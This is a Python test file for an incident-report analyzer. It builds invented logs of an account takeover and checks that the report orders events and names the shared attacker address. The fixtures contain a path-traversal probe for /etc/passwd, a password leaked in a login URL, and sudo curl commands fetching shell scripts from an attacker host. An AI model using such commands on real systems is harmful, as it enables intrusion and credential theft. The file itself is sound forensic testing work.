"""Stage 11.8 (Z, owner 2026-12-11): forest to tree. The report opens with the most likely scenario built from the
onsets of the key entity (new sources, spikes), linked only through shared entities; activity present from the
start is the baseline. Invented fixtures only (documentation addresses, example values).

The story the report must tell (the known truth of the case):
- all period: the account jdoe signs in to the web portal from the office address, and a scanner probes the portal
  with path traversal; that is the baseline;
- day 6: a request to the portal from an address never seen before carries jdoe's password in clear;
- day 9: a source that never held jdoe (vault audit) holds jdoe from that same address, with a spike;
- two hours later: a shell source never seen before holds a session of jdoe from that address and a download from it;
- day 12: a mail source never seen before holds jdoe, with no other entity in common (it links to nothing).
- day 2 (field digest, 2026-12-11: "the initial entry makes no sense"): a backup source never seen before holds jdoe,
  with a spike, on a host nothing else names: a change before the chain that shares nothing with it is baseline,
  never how it started.
"""
import json
import re
import shutil
import sys
import tempfile
import unittest
from datetime import datetime, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(ROOT / "tests"))

from test_mapper_stream import stream_copy  # noqa: E402

from voyager import analyzers  # noqa: E402

KEY = "jdoe"
OFFICE, SCANNER, ATTACKER = "203.0.113.10", "198.51.100.200", "198.51.100.77"
PASSWORD = "Zq7mPw2xLk9"
H0 = int(datetime(2026, 10, 1, tzinfo=timezone.utc).timestamp())
DAYS = 14


def iso(h, m=0):
    return datetime.fromtimestamp(H0 + h * 3600 + m * 60, timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.000+00:00")


def web(h, m, ip, path):
    return {"_time": iso(h, m), "host": "portal-01", "index": "web", "sourcetype": "access",
            "_raw": f'{ip} - - [x] "GET {path} HTTP/1.1" 200 512 "-" "agent"'}


def build_story(src):
    src = Path(src)
    src.mkdir(parents=True)
    (src / "case.json").write_text(json.dumps({"seeds": [{"value": KEY, "slug": "01_jdoe", "earliest": "-14d",
                                                          "latest": "now", "done": True}]}), encoding="utf-8")
    raws = {"web__access": ({"index": "web", "sourcetype": "access"}, []),
            "vault__audit": ({"index": "vault", "sourcetype": "audit"}, []),
            "os__shell": ({"index": "os", "sourcetype": "shell"}, []),
            "mail__smtp": ({"index": "mail", "sourcetype": "smtp"}, []),
            "backup__jobs": ({"index": "backup", "sourcetype": "jobs"}, [])}
    w = raws["web__access"][1]
    for h in range(0, DAYS * 24, 6):                               # baseline: jdoe at work, all period
        w.append(web(h, 5, OFFICE, f"/portal/home?user={KEY}"))
    for h in range(1, DAYS * 24, 7):                               # baseline: a scanner, all period
        w.append(web(h, 9, SCANNER, f"/portal/..%2f..%2f..%2fetc%2fpasswd?user={KEY}"))
    w.append(web(150, 20, ATTACKER, f"/portal/login?user={KEY}&password={PASSWORD}"))       # the leak, day 6
    v = raws["vault__audit"][1]
    for i in range(40):                                            # day 9: a new source, with a spike
        v.append({"_time": iso(216, i), "host": "vault-01", "index": "vault", "sourcetype": "audit",
                  "_raw": f"op=read path=secret/prod/db{i % 4} user={KEY} remote_addr={ATTACKER} result=ok"})
    v.append({"_time": iso(215, 58), "host": "vault-01", "index": "vault", "sourcetype": "audit",
              "_raw": f"op=login user={KEY} remote_addr={ATTACKER} result=ok"})
    s = raws["os__shell"][1]
    s.append({"_time": iso(218, 2), "host": "app-02", "index": "os", "sourcetype": "shell",
              "_raw": f"sshd[811]: Accepted password for {KEY} from {ATTACKER} port 50211 ssh2"})
    for i in range(12):
        s.append({"_time": iso(218, 5 + i), "host": "app-02", "index": "os", "sourcetype": "shell",
                  "_raw": f"sudo: {KEY} : TTY=pts/0 ; COMMAND=/usr/bin/curl -s http://{ATTACKER}/x{i}.sh"})
    for i in range(30):                                            # day 2: unrelated, before the chain
        raws["backup__jobs"][1].append({"_time": iso(50, i), "host": "bk-01", "index": "backup", "sourcetype": "jobs",
                                        "_raw": f"job=nightly-{i} owner={KEY} status=done"})
    raws["mail__smtp"][1].append({"_time": iso(290, 0), "host": "mx-01", "index": "mail", "sourcetype": "smtp",
                                  "_raw": f"from=<{KEY}@corp.example> size=2048 status=sent"})
    st1 = {}
    for name, (meta, rows) in raws.items():
        for r in rows:
            hh = datetime.fromisoformat(r["_time"].replace(".000+00:00", "+00:00")).replace(minute=0, second=0)
            k = (meta["index"], meta["sourcetype"], hh.strftime("%Y-%m-%dT%H:%M:%S.000+00:00"))
            st1[k] = st1.get(k, 0) + 1
        f = src / "seeds" / "01_jdoe" / "raw" / name
        f.mkdir(parents=True)
        (f / "node.json").write_text(json.dumps(meta), encoding="utf-8")
        (f / "part-0001.jsonl").write_text("".join(json.dumps(r) + "\n" for r in rows), encoding="utf-8")
    d = src / "seeds" / "01_jdoe" / "stage1"
    d.mkdir(parents=True)
    (d / "part-0001.jsonl").write_text("".join(
        json.dumps({"index": i, "sourcetype": st, "_time": t, "count": str(n)}) + "\n"
        for (i, st, t), n in sorted(st1.items())), encoding="utf-8")


def section(text, start, end="\n## "):
    i = text.index(start)
    j = text.find(end, i + len(start))
    return text[i:j if j >= 0 else len(text)]


class StoryTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.mkdtemp()
        src = Path(cls.tmp) / "src"
        build_story(src)
        cls.ed = Path(cls.tmp) / "case"
        stream_copy(src, cls.ed)
        cls.out = Path(cls.tmp) / "out"
        cls.out.mkdir()
        an = analyzers.discover(None)["incident"]
        an.analyze(an.events(cls.ed), cls.out, {"title": "Case: Incident report", "entities_dir": str(cls.ed)})
        cls.md = (cls.out / "incident_report.md").read_text(encoding="utf-8")
        cls.raw = (cls.out / "incident_report.html").read_text(encoding="utf-8")
        cls.story = section(cls.md, "## What happened")
        cls.lines = [ln for ln in cls.story.splitlines() if re.match(r"\d+\. ", ln)]

    @classmethod
    def tearDownClass(cls):
        shutil.rmtree(cls.tmp, ignore_errors=True)

    def test_the_timeline_is_drawn_in_the_report(self):
        # owner, 2026-12-11 (#1): the timeline as a separate page or an iframe "simply doesn't fit at all"
        a = self.raw.index("<h2>Timeline</h2>")
        tl = self.raw[a:self.raw.index("<h2>", a + 5)]
        self.assertIn("<svg", tl)
        self.assertNotIn("graph.html", self.raw)
        self.assertNotIn("<iframe", self.raw)
        for lane in ("web · access", "vault · audit", "os · shell"):          # every source with a change or a step
            self.assertIn(f">{lane}</text>", tl)
        self.assertIn('href="#win-C', tl)                                        # each change opens its card
        self.assertIn('href="#step-', tl)                                        # each step its card
        self.assertIn('class="chain"', tl)                                       # the scenario's items, in order

    def line(self, needle):
        got = [ln for ln in self.lines if needle in ln]
        self.assertEqual(len(got), 1, (needle, self.story))
        return got[0]

    def test_the_scenario_comes_first(self):                                   # Z6
        self.assertEqual(re.findall(r"^## .*", self.md, re.M)[0], "## What happened")
        self.assertLess(self.raw.index("<h2>What happened</h2>"), self.raw.index("<h2>Timeline</h2>"))

    def test_the_onsets_in_order(self):                                        # Z1
        order = [next(i for i, ln in enumerate(self.lines) if s in ln)
                 for s in ("web · access", "vault · audit", "os · shell", "mail · smtp")]
        self.assertEqual(order, sorted(order), self.story)
        self.assertIn("first", self.line("vault · audit"))                    # a source that never held jdoe
        self.assertIn("spike", self.line("vault · audit"))

    def test_links_name_their_shared_entity(self):                             # Z5
        for s in ("vault · audit", "os · shell"):
            ln = self.line(s)
            self.assertIn(ATTACKER, ln)
            self.assertIn("shown", ln)
        self.assertIn("no shared entity", self.line("mail · smtp"))

    def test_the_leak_is_the_earlier_item_the_address_leads_back_to(self):     # Z4, Z5
        ln = self.line("web · access")
        self.assertIn(ATTACKER, ln)
        self.assertRegex(ln, r"(?i)password|credential")
        self.assertNotIn(PASSWORD, self.story)                                 # in clear only in Credentials found

    def test_the_scanning_is_the_baseline_not_the_entry(self):                 # Z4
        self.assertNotIn("Path traversal", "\n".join(self.lines))
        base = [ln for ln in self.story.splitlines() if ln.startswith("Baseline")]
        self.assertEqual(len(base), 1, self.story)
        self.assertIn("web · access", base[0])
        self.assertIn("Path traversal", base[0])

    def test_an_unrelated_earlier_change_is_baseline_not_the_start(self):     # Z4 (field digest)
        self.assertIn("web · access", self.lines[0])
        self.assertNotIn("backup · jobs", "\n".join(self.lines))
        base = next(ln for ln in self.story.splitlines() if ln.startswith("Baseline"))
        self.assertIn("backup · jobs", base)
        summ = section(self.md, "## Summary")
        self.assertNotIn("backup", next(ln for ln in summ.splitlines() if "How it started" in ln))

    def kinds_of(self, needle):
        """The kind lines (indented bullets) under the numbered line holding needle."""
        out, inside = [], False
        for ln in self.story.splitlines():
            if re.match(r"\d+\. ", ln):
                inside = needle in ln
            elif inside and ln.startswith("   - "):
                out.append(ln)
        return out

    def test_each_onset_says_what_its_events_are(self):                       # Z2
        shell = self.kinds_of("os · shell")
        cmd = [k for k in shell if "COMMAND=/usr/bin/curl -s http://<ip>/x<n>.sh" in k]
        self.assertEqual(len(cmd), 1, shell)
        self.assertIn("12 events", cmd[0])
        self.assertIn("sudo: <key> :", cmd[0])                                # where the account sits in them
        self.assertIn(f"http://{ATTACKER}/x0.sh", cmd[0])                     # one real example
        self.assertTrue(any("Accepted password for <key> from <ip>" in k and "1 event" in k for k in shell), shell)
        vault = self.kinds_of("vault · audit")
        self.assertTrue(any("op=read path=secret/prod/db<n> user=<key>" in k and "40 events" in k for k in vault),
                        vault)
        self.assertNotIn(PASSWORD, self.story)

    def test_kinds_in_time_order(self):                                         # Z2: the login, then the reads
        for needle, first, then in (("vault · audit", "op=login", "op=read"), ("os · shell", "Accepted", "sudo")):
            ks = self.kinds_of(needle)
            self.assertLess(next(i for i, k in enumerate(ks) if first in k), next(i for i, k in enumerate(ks) if then in k))

    def test_the_summary_sees_the_commands(self):                             # Z2: the content is understood
        summ = section(self.md, "## Summary")
        self.assertNotIn("commands", next((ln for ln in summ.splitlines() if "Not seen" in ln), ""))


if __name__ == "__main__":
    unittest.main()


class OldPullTest(unittest.TestCase):
    """Z2: an investigation pulled before kinds were counted says so and shows its kept sample events instead."""

    def test_an_old_pull_shows_its_samples_and_says_so(self):
        import sqlite3
        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        build_story(Path(tmp) / "src")
        ed = Path(tmp) / "case"
        stream_copy(Path(tmp) / "src", ed)
        con = sqlite3.connect(ed / "mapper.db")
        con.execute("DROP TABLE kind")
        con.execute("DROP TABLE kind_bin")
        con.commit()
        con.close()
        out = Path(tmp) / "out"
        out.mkdir()
        an = analyzers.discover(None)["incident"]
        an.analyze(an.events(ed), out, {"entities_dir": str(ed)})
        story = section((out / "incident_report.md").read_text(encoding="utf-8"), "## What happened")
        subs, inside = [], False
        for ln in story.splitlines():
            if re.match(r"\d+\. ", ln):
                inside = "os · shell" in ln
            elif inside and ln.startswith("   - "):
                subs.append(ln)
        self.assertIn("not counted", subs[0])
        self.assertTrue(any("sample event" in s and "COMMAND=/usr/bin/curl" in s for s in subs[1:]), subs)
